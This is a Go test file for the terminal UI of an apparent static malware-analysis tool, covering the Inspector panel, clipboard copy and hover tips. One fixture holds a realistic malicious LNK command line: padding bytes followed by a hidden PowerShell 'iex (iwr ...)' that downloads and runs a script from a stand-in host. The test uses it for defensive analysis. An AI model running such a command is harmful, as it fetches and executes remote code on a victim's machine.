package tui

import (
	"slices"
	"strings"
	"testing"

	tea "charm.land/bubbletea/v2"

	"staticbench/internal/bus"
	"staticbench/internal/evidence"
	"staticbench/internal/termsafe"
	"staticbench/internal/tui/views"
)

// lnkArgs is the shape of a real LNK's command line:
// 1,506 bytes of 0x1c, then the command.
var lnkArgs = strings.Repeat("\x1c", 1506) + `/c powershell -w hidden -ep bypass -c "iex (iwr http://198.51.100.7/a.ps1)"`

// TestLongValueInspector: a selected feature's long value is in the
// Inspector whole, wrapped, its padding one escape and a count; I copies
// the whole value (escaped for the clipboard), from the
// keyboard, the menu and the palette.
func TestLongValueInspector(t *testing.T) {
	var native []string
	was := nativeCopy
	nativeCopy = func(s string) tea.Cmd { native = append(native, s); return nil }
	defer func() { nativeCopy = was }()
	a := newEvidenceApp(t, fixtureSample(), 120, 50, nil)
	k, err := evidence.FeatureKey("lnk.cmd_line_args", lnkArgs)
	if err != nil {
		t.Fatal(err)
	}
	e := evidence.New(k, "lnk", lnkArgs)
	e.Kind = evidence.KindFeature
	a.ev.Apply(bus.EvidenceBatch{Buffer: a.buf.ID, Engine: "features", Evidence: []evidence.Evidence{e}})
	a.selectEvidence(k.String())
	a.focus = PanelEvidence
	text := strings.ReplaceAll(inspectorText(a), "│\n│ ", "")
	for _, want := range []string{"value · 1,581 chars", `\x1c ×1,506/c·powershell`, "198.51.100.7/a.ps1"} {
		if !strings.Contains(text, want) {
			t.Errorf("no %q in the Inspector:\n%s", want, inspectorText(a))
		}
	}
	walk := func(c tea.Cmd) {
		if c != nil {
			if m, ok := c().(tea.BatchMsg); ok {
				for _, c := range m {
					if c != nil {
						c()
					}
				}
			}
		}
	}
	walk(a.Run("copy.value", Args{Panel: PanelEvidence}))
	if len(native) != 1 || native[0] != termsafe.Text(lnkArgs) {
		t.Fatalf("copied %d: %.80q", len(native), native)
	}
	if !strings.Contains(a.status, "1,581 chars") {
		t.Errorf("status %q", a.status)
	}
	native = nil
	press(a, "I")
	if len(native) != 1 {
		t.Errorf("I copied %d times", len(native))
	}
	if !slices.ContainsFunc(menuTable[views.ObjEvidence], func(m menuSpec) bool { return m.Command == "copy.value" }) {
		t.Error("the evidence menu has no copy")
	}
	if c, ok := a.reg.Get("copy.value"); !ok || c.Title == "" {
		t.Error("no palette entry")
	}
}

// TestStructureRowInInspector: a Structure row that is no evidence puts
// its whole text in the Inspector; a row with evidence the evidence.
func TestStructureRowInInspector(t *testing.T) {
	a := newEvidenceApp(t, fixtureSample(), 120, 50, nil)
	p := a.panels[PanelCenter]
	p.Active = slices.Index(p.Views, views.View(a.structView))
	a.focus = PanelCenter
	if !a.structView.SelectLabel("headers") {
		t.Fatal("no headers row")
	}
	a.followCursor(PanelCenter)
	text := inspectorText(a)
	for _, want := range []string{"ROW ─", "headers", "value 0x0  512 B", "bytes 0x", "I copies it"} {
		if !strings.Contains(text, want) {
			t.Errorf("no %q in the Inspector:\n%s", want, text)
		}
	}
	if !a.structView.SelectLabel("image base") {
		t.Fatal("no image base row")
	}
	a.followCursor(PanelCenter)
	if text := inspectorText(a); strings.Contains(text, "ROW ─") || !strings.Contains(text, "image_base") {
		t.Errorf("a row with evidence:\n%s", text)
	}
}

// TestFeatureRowTip: hovering a feature row of the Evidence panel names
// its whole path, which the row shortens; its counts keep their own tip.
func TestFeatureRowTip(t *testing.T) {
	a := newEvidenceApp(t, fixtureSample(), 98, 30, nil)
	r, _ := a.layout.Rect(PanelEvidence)
	for y, l := range plain(a) {
		cells := []rune(l)
		if len(cells) < r.X+r.W {
			continue
		}
		row := string(cells[r.X : r.X+r.W])
		if !strings.Contains(row, "dll_chr") {
			continue
		}
		a.hover(r.X+3, y)
		if title, text := a.Tip(); title != "pe.dll_characteristics" || !strings.Contains(text, "short words") {
			t.Errorf("tip %q: %q", title, text)
		}
		a.hover(r.X+r.W-3, y)
		if title, _ := a.Tip(); title == "pe.dll_characteristics" {
			t.Errorf("the counts' tip is the path's")
		}
		return
	}
	t.Fatalf("no dll_chr row:\n%s", strings.Join(plain(a), "\n"))
}
